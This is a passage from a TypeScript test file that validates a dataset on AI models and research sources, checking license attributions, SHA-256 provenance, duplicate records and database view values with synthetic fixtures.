        softwareLicensesOnArxiv.push(`${row.source_id}: ${row.license_spdx}`)
      }
      if (!/arxiv\.org\/(?:abs|html)\//i.test(row.canonical_url) || !row.content_sha256) continue
      const html = htmlBySha.get(row.content_sha256)
      if (!html) continue
      let expected: string | null = null
      const block = html.match(/<div class="abs-license">[\s\S]*?<\/div>/i)?.[0]
      if (block) {
        const hrefMatch = block.match(
          /https?:\/\/(?:arxiv\.org\/licenses\/[^\s"'<>]+|creativecommons\.org\/(?:licenses|publicdomain)\/[^\s"'<>]+)/i
        )
        if (!hrefMatch) continue
        expected = mapArxivLicense(hrefMatch[0])
        if (!expected) continue
        checkedAbs += 1
      } else {
        const linkMatch = html.match(/<a[^>]*\bid=["']license-tr["'][^>]*>([\s\S]*?)<\/a>/i)
        if (!linkMatch?.[1]) continue
        expected = mapArxivHtmlLicenseText(linkMatch[1].replace(/<[^>]+>/g, ' ').trim())
        if (!expected) continue
        checkedHtml += 1
      }
      if (
        (expected === 'arXiv-Non-Exclusive-Distribution' || expected.startsWith('CC-BY-NC')) &&
        isPermissiveSnapshotLicense(row.license_spdx)
      ) {
        overclaims.push(`${row.source_id}: claims ${row.license_spdx}, HTML declares ${expected}`)
      }
      if (row.license_spdx !== expected) {
        mismatches.push(`${row.source_id}: ${row.license_spdx} !== ${expected}`)
      }
    }
    expect(checkedAbs).toBeGreaterThanOrEqual(90)
    expect(checkedHtml).toBeGreaterThanOrEqual(16)
    expect(softwareLicensesOnArxiv).toEqual([])
    expect(rows.filter((r) => r.license_spdx === 'arXiv-Attribution')).toEqual([])
    expect(overclaims).toEqual([])
    expect(mismatches).toEqual([])
  })

  test('Pass 4h rejects split-identity duplicate models sharing an HF repo URL while allowing quantized derivatives', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-pass4h-'))
    try {
      copyRepoToTmp(tmp)
      const sharedSource = {
        source_id: 'src-pass4h-shared-hf',
        source_kind: 'model_card',
        title: 'Pass 4h Shared HF Model Card Fixture',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01',
        captured_at: '2026-12-27T00:00:00Z',
        canonical_url: 'https://huggingface.co/test-org/shared-model-7b',
        wayback_url: null,
        license_spdx: 'Apache-2.0',
        storage_mode: 'metadata_only',
        content_sha256: null,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      appendFileSync(join(tmp, 'data', 'observations', 'sources.jsonl'), `${JSON.stringify(sharedSource)}\n`)

      const tier2Path = join(tmp, 'data', 'registries', 'models-tier2.jsonl')
      const baseTier2 = readFileSync(tier2Path, 'utf-8')
      const makeModel = (id: string, name: string) => ({
        id,
        family_id: 'mistral',
        org_id: 'other-industry',
        era_id: 'epoch-4-rlvr-agents-computer-use',
        tier: 2,
        name,
        release_date: '2026-01-01',
        parent_model_id: null,
        modality_class: 'llm_text',
        input_modalities: ['text'],
        output_modalities: ['text'],
        openness_level: 'L4_fully_open_science',
        license_spdx: 'Apache-2.0',
        architecture_type: 'dense',
        is_standalone_release: true,
        params_total_b: 7,
        params_active_b: 7,
        context_window_tokens: 32768,
        effective_context_95pct: null,
        post_training_tags: [],
        consumer_hw_runnable_date: null,
        primary_source_ids: ['src-pass4h-shared-hf'],
        summary: 'Synthetic fixture verifying Pass 4h HF-repo deduplication.'
      })

      // Negative: two non-quantized models sharing an identical HF repo URL must fail Pass 4h
      writeFileSync(
        tier2Path,
        `${baseTier2}${JSON.stringify(makeModel('other-industry/pass4h-base-a', 'Pass4h Base A'))}\n${JSON.stringify(makeModel('other-industry/pass4h-base-b', 'Pass4h Base B'))}\n`,
        'utf-8'
      )
      const badReport = validateDataset(tmp)
      expect(
        badReport.errors.some(
          (e) =>
            e.pass === 'policy' &&
            e.table === 'models_tier2' &&
            e.message.includes(
              'Split-identity duplicate models share identical Hugging Face repo https://huggingface.co/test-org/shared-model-7b'
            )
        )
      ).toBe(true)

      // Control: quantized derivatives (-gguf, -int4, -fp8) sharing the same HF repo URL are permitted
      writeFileSync(
        tier2Path,
        `${baseTier2}${JSON.stringify(makeModel('other-industry/pass4h-base-a', 'Pass4h Base A'))}\n${JSON.stringify(makeModel('other-industry/pass4h-base-a-gguf', 'Pass4h Base A GGUF'))}\n${JSON.stringify(makeModel('other-industry/pass4h-base-a-int4', 'Pass4h Base A INT4'))}\n${JSON.stringify(makeModel('other-industry/pass4h-base-a-fp8', 'Pass4h Base A FP8'))}\n`,
        'utf-8'
      )
      const okReport = validateDataset(tmp)
      expect(okReport.errors.some((e) => e.message.includes('Split-identity duplicate models'))).toBe(false)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('proprietary-domain sources never carry permissive snapshot licenses (R3 D1, R4 D2)', () => {
    const proprietaryHosts = new Set([
      'metaculus.com',
      'azbpartners.com',
      'simonwillison.net',
      'openai.com',
      'anthropic.com',
      'x.ai',
      'artificialintelligenceact.eu',
      'philadelphiafed.org',
      'newyorkfed.org',
      'chicagofed.org',
      'atlantafed.org',
      'dallasfed.org',
      'frbsf.org',
      'kansascityfed.org',
      'richmondfed.org',
      'clevelandfed.org',
      'minneapolisfed.org',
      'bostonfed.org',
      'justia.com',
      'dockets.justia.com',
      'rand.org',
      'bloomberg.com',
      'reuters.com',
      'wsj.com',
      'nytimes.com',
      'ft.com',
      'gartner.com',
      'mckinsey.com',
      'goldmansachs.com'
    ])
    const rows = readFileSync(join(REPO_ROOT, 'data', 'observations', 'sources.jsonl'), 'utf-8')
      .split('\n')
      .filter((l) => l.trim().length > 0)
      .map((l) => JSON.parse(l) as { source_id: string; canonical_url: string; license_spdx: string })

    let metaculusChecked = 0
    let azbChecked = 0
    let willisonChecked = 0
    let artificialIntelligenceActChecked = 0
    let nyfedChecked = 0
    let justiaChecked = 0
    const violations: string[] = []
    for (const row of rows) {
      const host = new URL(row.canonical_url).hostname.replace(/^www\./i, '').toLowerCase()
      if (host === 'metaculus.com') metaculusChecked += 1
      if (host === 'azbpartners.com') azbChecked += 1
      if (host === 'simonwillison.net') willisonChecked += 1
      if (host === 'artificialintelligenceact.eu') artificialIntelligenceActChecked += 1
      if (host === 'newyorkfed.org') nyfedChecked += 1
      if (host === 'dockets.justia.com' || host === 'justia.com') justiaChecked += 1
      if (proprietaryHosts.has(host) && isPermissiveSnapshotLicense(row.license_spdx)) {
        violations.push(`${row.source_id} (${host}): ${row.license_spdx}`)
      }
    }
    expect(metaculusChecked).toBeGreaterThanOrEqual(8)
    expect(azbChecked).toBeGreaterThanOrEqual(1)
    expect(willisonChecked).toBeGreaterThanOrEqual(2)
    expect(artificialIntelligenceActChecked).toBeGreaterThanOrEqual(3)
    expect(nyfedChecked).toBeGreaterThanOrEqual(4)
    expect(justiaChecked).toBeGreaterThanOrEqual(1)
    expect(violations).toEqual([])
  })

  test('non-government structured_digest_only cached HTMLs declaring All Rights Reserved or non-commercial restrictions without permissive grants never carry permissive snapshot licenses (R4 D2, R5 D1)', () => {
    const rawRoot = join(REPO_ROOT, '.cache', 'raw')
    if (!existsSync(rawRoot)) return
    const htmlBySha = new Map<string, string>()
    const walkHtml = (dir: string): void => {
      for (const entry of readdirSync(dir)) {
        const full = join(dir, entry)
        const st = statSync(full)
        if (st.isDirectory()) {
          walkHtml(full)
        } else if (entry.endsWith('.html')) {
          const buf = readFileSync(full)
          htmlBySha.set(createHash('sha256').update(buf).digest('hex'), buf.toString('utf-8'))
        }
      }
    }
    walkHtml(rawRoot)

    const rows = readFileSync(join(REPO_ROOT, 'data', 'observations', 'sources.jsonl'), 'utf-8')
      .split('\n')
      .filter((l) => l.trim().length > 0)
      .map(
        (l) =>
          JSON.parse(l) as {
            source_id: string
            canonical_url: string
            storage_mode: string
            content_sha256: string | null
            license_spdx: string
          }
      )

    let checked = 0
    const violations: string[] = []
    for (const row of rows) {
      if (row.storage_mode !== 'structured_digest_only' || !row.content_sha256) continue
      if (!isPermissiveSnapshotLicense(row.license_spdx)) continue
      const html = htmlBySha.get(row.content_sha256)
      if (!html) continue
      const host = new URL(row.canonical_url).hostname.replace(/^www\./i, '').toLowerCase()
      const isGovControl = host.endsWith('.gov') || host.endsWith('.gov.uk') || host.endsWith('.europa.eu')
      if (isGovControl) continue
      checked += 1
      const hasArr = /all rights reserved/i.test(html)
      const hasCc = /creativecommons\.org\/(?:licenses|publicdomain)|cc[- ]by/i.test(html)
      const hasNonComm =
        /commercial use is prohibited|non[- ]commercial use only|intended only for academic research/i.test(html)
      const hasPermissiveGrant =
        /creativecommons\.org\/(?:licenses|publicdomain)|cc[- ]by(?![- ]nc)|\bapache(?:\s+license)?\s+2\.0\b|\bmit\s+license\b/i.test(
          html
        )
      if ((hasArr && !hasCc) || (hasNonComm && !hasPermissiveGrant)) {
        violations.push(`${row.source_id} (${host}): ${row.license_spdx}`)
      }
    }
    expect(checked).toBeGreaterThanOrEqual(70)
    expect(violations).toEqual([])
  })

  test('duplicate canonical_url rows in sources.jsonl share identical license_spdx (R3 D2a)', () => {
    const rows = readFileSync(join(REPO_ROOT, 'data', 'observations', 'sources.jsonl'), 'utf-8')
      .split('\n')
      .filter((l) => l.trim().length > 0)
      .map((l) => JSON.parse(l) as { source_id: string; canonical_url: string; license_spdx: string })

    const byUrl = new Map<string, { source_id: string; license_spdx: string }[]>()
    for (const row of rows) {
      const list = byUrl.get(row.canonical_url) ?? []
      list.push(row)
      byUrl.set(row.canonical_url, list)
    }

    let sharedUrlsChecked = 0
    const mismatches: string[] = []
    for (const [url, list] of byUrl) {
      if (list.length <= 1) continue
      sharedUrlsChecked += 1
      const uniqueLicenses = new Set(list.map((item) => item.license_spdx))
      if (uniqueLicenses.size > 1) {
        mismatches.push(`${url}: ${list.map((item) => `${item.source_id}=${item.license_spdx}`).join(', ')}`)
      }
    }
    expect(sharedUrlsChecked).toBeGreaterThanOrEqual(4)
    expect(mismatches).toEqual([])
  })

  test('full_markdown_snapshot open-card YAML frontmatter license matches sources.jsonl (R3 D2b)', () => {
    const rows = readFileSync(join(REPO_ROOT, 'data', 'observations', 'sources.jsonl'), 'utf-8')
      .split('\n')
      .filter((l) => l.trim().length > 0)
      .map(
        (l) =>
          JSON.parse(l) as {
            source_id: string
            storage_mode: string
            local_path: string | null
            license_spdx: string
          }
      )

    const normalizeFrontmatterLicense = (raw: string): string | null => {
      const cleaned = raw
        .trim()
        .replace(/^["']|["']$/g, '')
        .replace(/^-\s*/, '')
        .trim()
        .toLowerCase()
      if (cleaned.length === 0 || cleaned === 'other') return null
      if (cleaned === 'https://creativecommons.org/licenses/by/4.0/') return 'cc-by-4.0'
      if (cleaned === 'odc-by') return 'odc-by-1.0'
      return cleaned
    }

    let checked = 0
    const mismatches: string[] = []
    for (const row of rows) {
      if (row.storage_mode !== 'full_markdown_snapshot' || !row.local_path) continue
      const content = readFileSync(join(REPO_ROOT, row.local_path), 'utf-8')
      const fm = content.match(/^---\r?\n([\s\S]*?)\r?\n---/)
      if (!fm?.[1]) continue
      const licenseLine = fm[1].match(/^license:\s*(.+)$/m)
      if (!licenseLine?.[1]) continue
      const normalized = normalizeFrontmatterLicense(licenseLine[1])
      if (!normalized) continue
      checked += 1
      if (normalized !== row.license_spdx.toLowerCase()) {
        mismatches.push(`${row.source_id}: sources.jsonl=${row.license_spdx} vs frontmatter=${normalized}`)
      }
    }
    expect(checked).toBeGreaterThanOrEqual(200)
    expect(mismatches).toEqual([])
  })

  test('ATTRIBUTION.md arXiv rows accurately reflect sources.jsonl licenses (R3 D3, R4 D4)', () => {
    const rows = readFileSync(join(REPO_ROOT, 'data', 'observations', 'sources.jsonl'), 'utf-8')
      .split('\n')
      .filter((l) => l.trim().length > 0)
      .map((l) => JSON.parse(l) as { source_id: string; canonical_url: string; license_spdx: string })

    const byArxivId = new Map<string, Set<string>>()
    for (const row of rows) {
      const m = row.canonical_url.match(/arxiv\.org\/(?:abs|html|pdf)\/(\d{4}\.\d{4,5})/i)
      if (!m?.[1]) continue
      const set = byArxivId.get(m[1]) ?? new Set<string>()
      set.add(row.license_spdx)
      byArxivId.set(m[1], set)
    }

    const licenseTokenRe: Readonly<Record<string, RegExp>> = {
      'arXiv-Non-Exclusive-Distribution': /arxiv|non-exclusive/i,
      'arXiv-Attribution': /arxiv|non-exclusive/i,
      'CC-BY-NC-ND-4.0': /cc[- ]by[- ]nc[- ]nd/i,
      'CC-BY-NC-SA-4.0': /cc[- ]by[- ]nc[- ]sa/i,
      'CC-BY-SA-4.0': /cc[- ]by[- ]sa/i,
      'CC0-1.0': /cc0/i,
      MIT: /\bmit\b/i
    }
    const independentCcByHostRe =
      /(?:epoch\.ai|huggingface\.co|ourworldindata\.org|radar\.cloudflare\.com|cso\.ie|ec\.europa\.eu|dataprovenance\.org|crfm\.stanford\.edu|eca\.europa\.eu|onetcenter\.org|ilostat\.ilo\.org|ggdc\.net)/i

    const attributionLines = readFileSync(join(REPO_ROOT, 'ATTRIBUTION.md'), 'utf-8').split('\n')
    let rowsChecked = 0
    const violations: string[] = []
    attributionLines.forEach((line, idx) => {
      if (!line.startsWith('|')) return
      const cols = line.split('|').map((c) => c.trim())
      const titleCol = cols[1] ?? ''
      const sourceCol = cols[2] ?? ''
      const licenseCol = cols[3] ?? ''
      const notesCol = cols[4] ?? ''
      const combined = `${titleCol} ${sourceCol} ${notesCol}`
      if (!/arxiv\.org|arxiv:/i.test(combined)) return
      const citedIds = new Set<string>()
      for (const m of combined.matchAll(/\b(\d{4}\.\d{4,5})\b/g)) {
        if (m[1]) citedIds.add(m[1])
      }
      if (citedIds.size === 0) return

      const nonCcByLicenses = new Set<string>()
      let hasCcBy4 = false
      let foundAny = false
      for (const id of citedIds) {
        const lics = byArxivId.get(id)
        if (!lics) continue
        foundAny = true
        for (const lic of lics) {
          if (lic === 'CC-BY-4.0') hasCcBy4 = true
          else nonCcByLicenses.add(lic)
        }
      }
      if (!foundAny) return
      rowsChecked += 1

      const citesArxivInPrimaryCol = /arxiv\.org|arxiv:/i.test(sourceCol) || /arxiv/i.test(titleCol)
      if (citesArxivInPrimaryCol && nonCcByLicenses.size > 0) {
        if (/^\*{0,2}cc[- ]by[- ]4\.0\*{0,2}(?:\s*\([^)]*\))?$/i.test(licenseCol)) {
          violations.push(`ATTRIBUTION.md:${idx + 1} blanket CC-BY-4.0 over [${[...nonCcByLicenses].join(', ')}]`)
        }
        for (const lic of nonCcByLicenses) {
          const re = licenseTokenRe[lic]
          if (re && !re.test(licenseCol)) {
            violations.push(`ATTRIBUTION.md:${idx + 1} missing ${lic} in "${licenseCol}"`)
          }
        }
      }
      if (!hasCcBy4 && !independentCcByHostRe.test(sourceCol) && /\bcc[- ]by[- ]4\.0\b/i.test(licenseCol)) {
        violations.push(`ATTRIBUTION.md:${idx + 1} claims CC-BY-4.0 with 0 CC-BY-4.0 arXiv papers ("${licenseCol}")`)
      }
    })
    expect(rowsChecked).toBeGreaterThanOrEqual(15)
    expect(violations).toEqual([])
  })

  test('ATTRIBUTION.md, AGENTS.md, and findings.jsonl never flag 100%-SHA-captured hosts as WAF-403 / null-SHA (R5 D3, R9 D4)', () => {
    const rows = readFileSync(join(REPO_ROOT, 'data', 'observations', 'sources.jsonl'), 'utf-8')
      .split('\n')
      .filter((l) => l.trim().length > 0)
      .map((l) => JSON.parse(l) as { canonical_url: string; content_sha256: string | null })

    const byHost = new Map<string, { total: number; nullSha: number }>()
    for (const row of rows) {
      const host = new URL(row.canonical_url).hostname.replace(/^www\./i, '').toLowerCase()
      const entry = byHost.get(host) ?? { total: 0, nullSha: 0 }
      entry.total += 1
      if (!row.content_sha256) entry.nullSha += 1
      byHost.set(host, entry)
    }

    const hostRe = /\b([a-z0-9-]+(?:\.[a-z0-9-]+)+)\b/gi
    const wafClausePatterns = [
      /(?:honest\s+`?null`?(?:-SHA|\s+SHA(?:-256)?|\s+`?content_sha256)?|content_sha256:\s*null|WAF-403(?:\/timeout)?\s+hosts?\s*:)[^;)\n|]*/gi,
      /`?[a-z0-9-]+(?:\.[a-z0-9-]+)+`?\s*\([^)\n]*(?:null`?\s*SHA|WAF-403|HTTP\s*`?403`?)[^)\n]*\)/gi,
      /hosts?\s*\(([^)\n]+)\)\s+(?:returned|hit)\s+(?:WAF-403|HTTP\s*403)/gi,
      /`?[a-z0-9-]+(?:\.[a-z0-9-]+)+`?\s+(?:WAF-403|JS challenge|DataDome|CloudFront|Cloudflare)/gi,
      /\(([^)\n]+)\)\s*[^;)\n|]*(?:returned|hit)\s+(?:HTTP\s*`?403`?|WAF-403)/gi,
      /(?:[^.;\n|]|\.(?=[a-z0-9-]))+?\b(?:carry|carries)\s+honest\s+`?(?:null|content_sha256:\s*null)`?(?:-SHA|\s+SHA(?:-256)?)?/gi
    ]

    const extractFlaggedHosts = (text: string): string[] => {
      const flagged = new Set<string>()
      for (const re of wafClausePatterns) {
        re.lastIndex = 0
        for (const m of text.matchAll(re)) {
          const seg = m[0]
          for (const hm of seg.matchAll(hostRe)) {
            const candidate = hm[1]?.toLowerCase().replace(/^www\./, '')
            if (candidate && byHost.has(candidate)) flagged.add(candidate)
          }
        }
      }
      return [...flagged]
    }

    const checkedHosts = new Set<string>()
    const violations: string[] = []

    for (const docRel of ['ATTRIBUTION.md', 'AGENTS.md']) {
      const lines = readFileSync(join(REPO_ROOT, docRel), 'utf-8').split('\n')
      lines.forEach((line, idx) => {
        for (const host of extractFlaggedHosts(line)) {
          checkedHosts.add(host)
          const stats = byHost.get(host)
          if (stats && stats.nullSha === 0) {
            violations.push(`${docRel}:${idx + 1} flags ${host} (${stats.total}/${stats.total} SHA-verified)`)
          }
        }
      })
    }

    const findings = readFileSync(join(REPO_ROOT, 'data', 'synthesis', 'findings.jsonl'), 'utf-8')
      .split('\n')
      .filter((l) => l.trim().length > 0)
      .map(
        (l) =>
          JSON.parse(l) as {
            finding_id: string
            headline_claim?: string
            quantitative_effect_summary?: string
            counter_evidence_and_limits?: string
          }
      )
    for (const f of findings) {
      const prose = `${f.headline_claim ?? ''} ${f.quantitative_effect_summary ?? ''} ${f.counter_evidence_and_limits ?? ''}`
      for (const host of extractFlaggedHosts(prose)) {
        checkedHosts.add(host)
        const stats = byHost.get(host)
        if (stats && stats.nullSha === 0) {
          violations.push(`${f.finding_id} flags ${host} (${stats.total}/${stats.total} SHA-verified)`)
        }
      }
    }

    expect(checkedHosts.size).toBeGreaterThanOrEqual(25)
    expect(violations).toEqual([])
  })

  test('commercial FRED indices never carry permissive licenses and UK Crown domains use OGL-UK-3.0 rather than Public-Domain (R6 D3)', () => {
    const rows = readFileSync(join(REPO_ROOT, 'data', 'observations', 'sources.jsonl'), 'utf-8')
      .split('\n')
      .filter((l) => l.trim().length > 0)
      .map((l) => JSON.parse(l) as { source_id: string; canonical_url: string; license_spdx: string })

    let commercialFredChecked = 0
    let ukCrownChecked = 0
    const violations: string[] = []
    for (const row of rows) {
      const parsed = new URL(row.canonical_url)
      const host = parsed.hostname.replace(/^www\./i, '').toLowerCase()
      if (host === 'fred.stlouisfed.org') {
        const seriesId = (parsed.searchParams.get('id') ?? '').toUpperCase()
        if (seriesId === 'BAA10Y' || seriesId.startsWith('BAML')) {
          commercialFredChecked += 1
          if (isPermissiveSnapshotLicense(row.license_spdx)) {
            violations.push(`${row.source_id} (FRED ${seriesId}): ${row.license_spdx}`)
          }
        }
      }
      if (host === 'gov.uk' || host.endsWith('.gov.uk') || host === 'judiciary.uk' || host.endsWith('.judiciary.uk')) {
        ukCrownChecked += 1
        if (row.license_spdx === 'Public-Domain' || row.license_spdx === 'US-Public-Domain') {
          violations.push(`${row.source_id} (${host}): ${row.license_spdx}`)
        }
      }
    }
    expect(commercialFredChecked).toBeGreaterThanOrEqual(3)
    expect(ukCrownChecked).toBeGreaterThanOrEqual(10)
    expect(violations).toEqual([])
  })

  test('sources.jsonl contains zero synthetic metadata-string SHA-256 hashes (R6 D4)', () => {
    const shaHex = (s: string): string => createHash('sha256').update(s).digest('hex')
    const rows = readFileSync(join(REPO_ROOT, 'data', 'observations', 'sources.jsonl'), 'utf-8')
      .split('\n')
      .filter((l) => l.trim().length > 0)
      .map(
        (l) =>
          JSON.parse(l) as {
            source_id: string
            canonical_url: string
            published_at: string
            content_sha256: string | null
          }
      )

    let checked = 0
    const violations: string[] = []
    for (const row of rows) {
      if (!row.content_sha256) continue
      checked += 1
      const synthetic = [
        ['id::url::pub', shaHex(`${row.source_id}::${row.canonical_url}::${row.published_at}`)],
        ['id::url', shaHex(`${row.source_id}::${row.canonical_url}`)],
        ['url', shaHex(row.canonical_url)],
        ['id', shaHex(row.source_id)]
      ] as const
      for (const [label, digest] of synthetic) {
        if (row.content_sha256 === digest) {
          violations.push(`${row.source_id}: matches synthetic sha256(${label})`)
        }
      }
    }
    expect(checked).toBeGreaterThanOrEqual(1700)
    expect(violations).toEqual([])
  })

  test('Pass 4b.3 catches duplicate (model_id, source_id) compute records while allowing distinct sources (R6 D5)', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4b3-'))
    try {
      copyRepoToTmp(tmp)
      const computePath = join(tmp, 'data', 'observations', 'compute.jsonl')
      const origCompute = readFileSync(computePath, 'utf-8').trimEnd()
      const templateRow = JSON.parse(origCompute.split('\n')[0] ?? '{}') as Record<string, unknown>
      const dupRow1 = {
        ...templateRow,
        record_id: 'comp-p4b3-dup-1',
        model_id: 'openai/gpt-4o-may-2024',
        source_id: 'src-epoch-notable-ai-models-2026-12-24'
      }
      const dupRow2 = {
        ...templateRow,
        record_id: 'comp-p4b3-dup-2',
        model_id: 'openai/gpt-4o-may-2024',
        source_id: 'src-epoch-notable-ai-models-2026-12-24'
      }
      const distinctRow = {
        ...templateRow,
        record_id: 'comp-p4b3-distinct-ok',
        model_id: 'openai/gpt-4o-may-2024',
        source_id: 'src-system-card-gpt-4o-2024'
      }
      writeFileSync(
        computePath,
        `${origCompute}\n${JSON.stringify(dupRow1)}\n${JSON.stringify(dupRow2)}\n${JSON.stringify(distinctRow)}\n`,
        'utf-8'
      )
      const rep = validateDataset(tmp)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'policy' &&
            e.table === 'compute' &&
            e.location.includes('comp-p4b3-dup-2') &&
            e.message.includes('duplicate compute record')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.location.includes('comp-p4b3-distinct-ok'))).toBe(false)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('every sources.jsonl record is referenced across canonical tables (zero unreferenced sources, R6 D5)', () => {
    const refFields = new Set([
      'source_id',
      'independent_source_id',
      'source_ids',
      'primary_source_ids',
      'secondary_source_ids',
      'source_id_citation'
    ])
    const referenced = new Set<string>()
    const collectRefs = (val: unknown): void => {
      if (Array.isArray(val)) {
        for (const item of val) collectRefs(item)
        return
      }
      if (val && typeof val === 'object') {
        for (const [key, nested] of Object.entries(val)) {
          if (refFields.has(key)) {
            if (typeof nested === 'string' && nested.length > 0) {
              referenced.add(nested)
            } else if (Array.isArray(nested)) {
              for (const id of nested) {
                if (typeof id === 'string' && id.length > 0) referenced.add(id)
              }
            }
          } else {
            collectRefs(nested)
          }
        }
      }
    }

    const rep = validateDataset(REPO_ROOT)
    for (const [table, rows] of Object.entries(rep.parsed)) {
      if (table === 'sources') continue
      for (const row of rows) collectRefs(row)
    }

    const unreferenced = rep.parsed.sources
      .map((r) => String(r.source_id ?? ''))
      .filter((sid) => sid.length > 0 && !referenced.has(sid))
    expect(rep.parsed.sources.length).toBeGreaterThanOrEqual(1828)
    expect(unreferenced).toEqual([])
  })

  test('ATTRIBUTION.md contains zero stale storage_mode metadata_only or legacy arXiv Attribution strings (R6 D5)', () => {
    const text = readFileSync(join(REPO_ROOT, 'ATTRIBUTION.md'), 'utf-8')
    expect(text).not.toMatch(/storage_mode:\s*metadata_only/i)
    expect(text).not.toContain('`metadata_only`')
    expect(text).not.toContain('arXiv Attribution')
  })

  test('v_macro_capex_and_labor_share aligns BEA Y034 (info_proc_equip) and B985 (software) accurately (R7 D1)', () => {
    const tmpDist = mkdtempSync(join(tmpdir(), 'ai-research-r7-d1-'))
    try {
      const built = buildDatabase(REPO_ROOT, tmpDist)
      const db = new Database(built.dbPath, { readonly: true })
      try {
        const q2000 = db
          .query(
            "SELECT software_usd_b, software_pct_gdp, info_proc_equip_usd_b, info_proc_equip_pct_gdp FROM v_macro_capex_and_labor_share WHERE period = '2000-Q4'"
          )
          .get() as {
          software_usd_b: number
          software_pct_gdp: number
          info_proc_equip_usd_b: number
          info_proc_equip_pct_gdp: number
        } | null
        const q2026 = db
          .query(
            "SELECT software_usd_b, software_pct_gdp, info_proc_equip_usd_b, info_proc_equip_pct_gdp FROM v_macro_capex_and_labor_share WHERE period = '2026-Q3'"
          )
          .get() as {
          software_usd_b: number
          software_pct_gdp: number
          info_proc_equip_usd_b: number
          info_proc_equip_pct_gdp: number
        } | null
        expect(q2000).toEqual({
          software_usd_b: 161.654,
          software_pct_gdp: 1.549,
          info_proc_equip_usd_b: 303.843,
          info_proc_equip_pct_gdp: 2.912
        })
        expect(q2026).toEqual({
          software_usd_b: 839.294,
          software_pct_gdp: 2.538,
          info_proc_equip_usd_b: 940.401,
          info_proc_equip_pct_gdp: 2.844
        })
      } finally {
        db.close()
      }
    } finally {
      rmSync(tmpDist, { recursive: true, force: true })
    }
  })

  test('*.europa.eu institutional sources never claim Public-Domain or US-Public-Domain (R7 D2)', () => {
    const rows = readFileSync(join(REPO_ROOT, 'data', 'observations', 'sources.jsonl'), 'utf-8')
      .split('\n')
      .filter((l) => l.trim().length > 0)
      .map((l) => JSON.parse(l) as { source_id: string; canonical_url: string; license_spdx: string })

    let euChecked = 0
    const violations: string[] = []
    for (const row of rows) {
      const host = new URL(row.canonical_url).hostname.replace(/^www\./i, '').toLowerCase()
      if (host === 'europa.eu' || host.endsWith('.europa.eu')) {
        euChecked += 1
        if (row.license_spdx === 'Public-Domain' || row.license_spdx === 'US-Public-Domain') {
          violations.push(`${row.source_id} (${host}): ${row.license_spdx}`)
        }
      }
    }
    expect(euChecked).toBeGreaterThanOrEqual(10)
    expect(violations).toEqual([])
  })

  test('Pass 4ae temporal-causality guard rejects external evaluators post-dating source.captured_at while allowing ai-research syntheses (R7 D4)', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-r7-d4-'))
    try {
      copyRepoToTmp(tmp)
      const secPath = join(tmp, 'data', 'audits', 'security-audits.jsonl')
      const origSec = readFileSync(secPath, 'utf-8').trimEnd()
      const base = {
        security_domain: 'cyber_offense_defense',
        asymmetry_role: 'enterprise_baseline_latency',
        evaluator_org_id: null,
        target_system: 'Synthetic Temporal Causality Target',
        target_model_id: null,
        eval_framework: 'Synthetic Suite',
        threat_vector_summary: 'Synthetic defensive test summary for temporal causality guard.',
        empirical_metric_name: 'test_metric',
        empirical_metric_value: 10,
        empirical_metric_unit: 'pct',
        baseline_metric_value: null,
        baseline_metric_unit: null,
        baseline_comparison_notes: 'Synthetic comparison note.',
        defensive_countermeasure_maturity: 'partial_mitigation',
        real_world_incident_confirmed: false,
        evidence_tier: 'E1_DISCLOSED_EXACT',
        regulatory_capture_or_hype_notes: null,
        counter_evidence_summary: 'Synthetic counter-evidence summary.',
        linked_blocker_ids: ['blk/adversarial-agentic-security'],
        source_id: 'src-cyber-nvd-api-total-2026',
        independent_source_id: null
      }
      const badExternal = {
        ...base,
        audit_id: 'sec-test-temporal-external-bad',
        evaluator_name: 'NIST National Vulnerability Database',
        evaluated_at: '2026-12-27'
      }
      const okSynthesis = {
        ...base,
        audit_id: 'sec-test-temporal-synthesis-ok',
        evaluator_name: 'ai-research Ring 4 Synthesis Control',
        evaluated_at: '2026-12-27'
      }
      writeFileSync(secPath, `${origSec}\n${JSON.stringify(badExternal)}\n${JSON.stringify(okSynthesis)}\n`, 'utf-8')
      const rep = validateDataset(tmp)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'policy' &&
            e.table === 'security_audits' &&
            e.location.includes('sec-test-temporal-external-bad') &&
            e.message.includes('Pass 4ae temporal-causality guard')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('sec-test-temporal-synthesis-ok') &&
            e.message.includes('Pass 4ae temporal-causality guard')
        )
      ).toBe(false)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 3, Phase 4, Phase 5, Phase 6, Phase 7, Phase 8, Phase 9, Phase 10, and Phase 11 audited sources contain zero synthetic JSON metadata SHA-256 hashes (R8 D1 + P5..P11 W4)', () => {
    const shaHex = (s: string): string => createHash('sha256').update(s).digest('hex')
    const p3 = computePhase3SourceIds(REPO_ROOT)
    const p4 = computePhase4SourceIds(REPO_ROOT)
    const p5 = computePhase5SourceIds(REPO_ROOT)
    const p6 = computePhase6SourceIds(REPO_ROOT)
    const p7 = computePhase7SourceIds(REPO_ROOT)
    const p8 = computePhase8SourceIds(REPO_ROOT)
    const p9 = computePhase9SourceIds(REPO_ROOT)
    const p10 = computePhase10SourceIds(REPO_ROOT)
    const p11 = computePhase11SourceIds(REPO_ROOT)
    const auditedIds = new Set<string>([...p3, ...p4, ...p5, ...p6, ...p7, ...p8, ...p9, ...p10, ...p11])
    const rows = readFileSync(join(REPO_ROOT, 'data', 'observations', 'sources.jsonl'), 'utf-8')
      .split('\n')
      .filter((l) => l.trim().length > 0)
      .map(
        (l) =>
          JSON.parse(l) as {
            source_id: string
            canonical_url: string
            source_kind: string
            title: string
            authors_or_org: string
            published_at: string
            content_sha256: string | null
          }
      )

    let checked = 0
    const violations: string[] = []
    for (const row of rows) {
      if (!auditedIds.has(row.source_id)) continue
      checked += 1
      if (!row.content_sha256) continue
      const jsonHash = shaHex(
        JSON.stringify({
          canonical_url: row.canonical_url,
